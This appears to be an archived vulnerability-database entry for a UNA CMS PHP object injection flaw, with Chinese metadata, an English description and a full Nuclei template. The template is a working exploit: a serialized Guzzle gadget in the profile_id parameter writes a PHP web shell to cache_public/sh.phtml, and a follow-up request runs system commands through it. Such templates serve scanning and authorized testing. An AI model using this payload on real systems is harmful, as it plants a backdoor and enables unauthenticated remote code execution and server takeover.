---
title: 'una-cms-rce: UNA CMS <= 14.0.0-RC4 - PHP Object Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: UNA CMS
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/una-cms-rce.yaml
biupoc_url: https://poc.biu.life/ti/vPrnI-e9KyJpxFIT_KGcz5Tcwq_FT6MNM94g9h_raus4gbpgAFfEMRTyvwlWo5FWH_3pQUnKRTK_a8QpHL21xA-Uh-lHJERRrkjRq6KV
references:
- https://www.exploit-db.com/exploits/52139
- https://karmainsecurity.com/KIS-2025-01
- https://karmainsecurity.com/pocs/CVE-2025-32101.php
- https://seclists.org/fulldisclosure/2025/Apr/15
- https://vulncheck.com/advisories/una-cms-900-rc1-1400-rc4-php-object-injection
- https://www.cvedetails.com/cve/CVE-2025-66571/
- https://cvefeed.io/vuln/detail/CVE-2025-66571
- https://pentest-tools.com/vulnerabilities-exploits/una-cms-1400-rc-php-object-injection_26985
- https://github.com/unacms/una
- https://unacms.com
---

# una-cms-rce: UNA CMS <= 14.0.0-RC4 - PHP Object Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vPrnI-e9KyJpxFIT_KGcz5Tcwq_FT6MNM94g9h_raus4gbpgAFfEMRTyvwlWo5FWH_3pQUnKRTK_a8QpHL21xA-Uh-lHJERRrkjRq6KV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UNA CMS
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

The vulnerability is located in the /template/scripts/BxBaseMenuSetAclLevel.php script. Specifically, within the BxBaseMenuSetAclLevel::getCode() method. When calling this method, user input passed through the "profile_id" POST parameter is not properly sanitized before being used in a call to the unserialize() PHP function. This can be exploited by remote, unauthenticated attackers to inject arbitrary PHP objects into the application scope, allowing them to perform a variety of attacks, such as writing and executing arbitrary PHP code.

## PoC

```yaml
id: una-cms-rce

info:
  name: UNA CMS <= 14.0.0-RC4 - PHP Object Injection
  author: iamnoooob,rootxharsh,pdresearch
  severity: critical
  description: |
    The vulnerability is located in the /template/scripts/BxBaseMenuSetAclLevel.php script. Specifically, within the BxBaseMenuSetAclLevel::getCode() method. When calling this method, user input passed through the "profile_id" POST parameter is not properly sanitized before being used in a call to the unserialize() PHP function. This can be exploited by remote, unauthenticated attackers to inject arbitrary PHP objects into the application scope, allowing them to perform a variety of attacks, such as writing and executing arbitrary PHP code.
  impact: |
    Unauthenticated attackers can inject arbitrary PHP objects through the profile_id parameter, allowing remote code execution and complete server compromise.
  remediation: |
    Upgrade to UNA CMS version 14.0.0 or later that properly validates and sanitizes serialized input.
  reference:
    - https://www.exploit-db.com/exploits/52139
    - https://karmainsecurity.com/KIS-2025-01
  metadata:
    verified: true
    max-request: 2
    fofa-query: body="Powered by UNA"
  tags: una-cms,php,rce,vuln

variables:
  cmd: "echo '{{randstr}}'. system('id') . '{{randstr}}';"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /menu.php HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        Content-Type: application/x-www-form-urlencoded

        o=sys_set_acl_level&a=SetAclLevel&level_id=1&profile_id=O%3A31%3A%22GuzzleHttp%5CCookie%5CFileCookieJar%22%3A3%3A%7Bs%3A40%3A%22%00GuzzleHttp%5CCookie%5CFileCookieJar%00cookies%22%3Ba%3A1%3A%7Bi%3A0%3BO%3A27%3A%22GuzzleHttp%5CCookie%5CSetCookie%22%3A1%3A%7Bs%3A33%3A%22%00GuzzleHttp%5CCookie%5CSetCookie%00data%22%3Ba%3A2%3A%7Bs%3A7%3A%22Expires%22%3Bs%3A0%3A%22%22%3Bs%3A5%3A%22Value%22%3Bs%3A49%3A%22%3C%3Fphp+eval%28base64_decode%28%24_SERVER%5B%27HTTP_X%27%5D%29%29%3B+%3F%3E%22%3B%7D%7D%7Ds%3A41%3A%22%00GuzzleHttp%5CCookie%5CFileCookieJar%00filename%22%3Bs%3A23%3A%22.%2Fcache_public%2Fsh.phtml%22%3Bs%3A52%3A%22%00GuzzleHttp%5CCookie%5CFileCookieJar%00storeSessionCookies%22%3Bb%3A1%3B%7D

    matchers:
      - type: status
        status:
          - 200
        internal: true

  - raw:
      - |
        GET /cache_public/sh.phtml HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        X: {{base64(cmd)}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{randstr}}'
          - 'uid='
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        internal: false
        name: id
        group: 1
        regex:
          - '(?s){{randstr}}(.*?){{randstr}}'
# digest: 4a0a00473045022047995af54a3371a7a874a1ac349eb0848a9496987f029d6698a23a2519180539022100d347678463eaccb7195ee39e5c53924c899614324eba2610052e52097e4ce846:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_una-cms-rce-una-cms-14-0-0-rc4-php-object-injection.yaml`](../../pocs/2026/2026_una-cms-rce-una-cms-14-0-0-rc4-php-object-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/una-cms-rce.yaml
- https://www.exploit-db.com/exploits/52139
- https://karmainsecurity.com/KIS-2025-01
- https://karmainsecurity.com/pocs/CVE-2025-32101.php
- https://seclists.org/fulldisclosure/2025/Apr/15
- https://vulncheck.com/advisories/una-cms-900-rc1-1400-rc4-php-object-injection
- https://www.cvedetails.com/cve/CVE-2025-66571/
- https://cvefeed.io/vuln/detail/CVE-2025-66571
- https://pentest-tools.com/vulnerabilities-exploits/una-cms-1400-rc-php-object-injection_26985
- https://github.com/unacms/una
- https://unacms.com
